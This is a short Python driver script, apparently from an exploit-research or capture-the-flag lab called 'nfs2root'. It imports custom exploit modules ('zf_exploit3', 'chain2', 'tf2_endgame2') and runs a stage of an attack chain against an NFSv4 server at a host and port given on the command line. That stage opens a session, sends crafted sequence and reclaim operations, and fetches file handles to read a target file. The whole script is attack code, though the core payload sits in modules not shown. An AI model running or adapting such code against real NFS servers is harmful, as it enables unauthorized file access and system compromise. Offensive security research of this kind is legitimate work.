import os, sys
HOST=sys.argv[1]; PORT=int(sys.argv[2])
os.environ.setdefault("TF_QUIET","1"); os.environ.setdefault("TF_KC","0")
sys.argv=[sys.argv[0],HOST,str(PORT),"endgame"]
sys.path.insert(0,"/home/lab/nfs2root/experiments")
import tf2_endgame2 as T, chain2 as C2, zf_exploit3 as Z
ch=T._new_chain()
carrier,c,r=ch.cn.create_session(100,4,"carrier")
print("carrier",carrier.hex()[:12],c,r)
ch.cn.seq+=1
st,body,_=ch.cn.call([Z.op_sequence(carrier,ch.cn.seq,0,0),C2.op_reclaim_complete()],label="rc")
print("rc st",st,Z.walk(body)[1][:2])
try:
    dirfh=ch.cn.export_fh(carrier)
    print("dirfh",None if not dirfh else dirfh.hex())
    fh=ch.cn.lookup_fh(carrier,dirfh,b"LISEZMOI.txt")
    print("fh",None if not fh else fh.hex())
except Exception as e:
    print("EXC",repr(e))
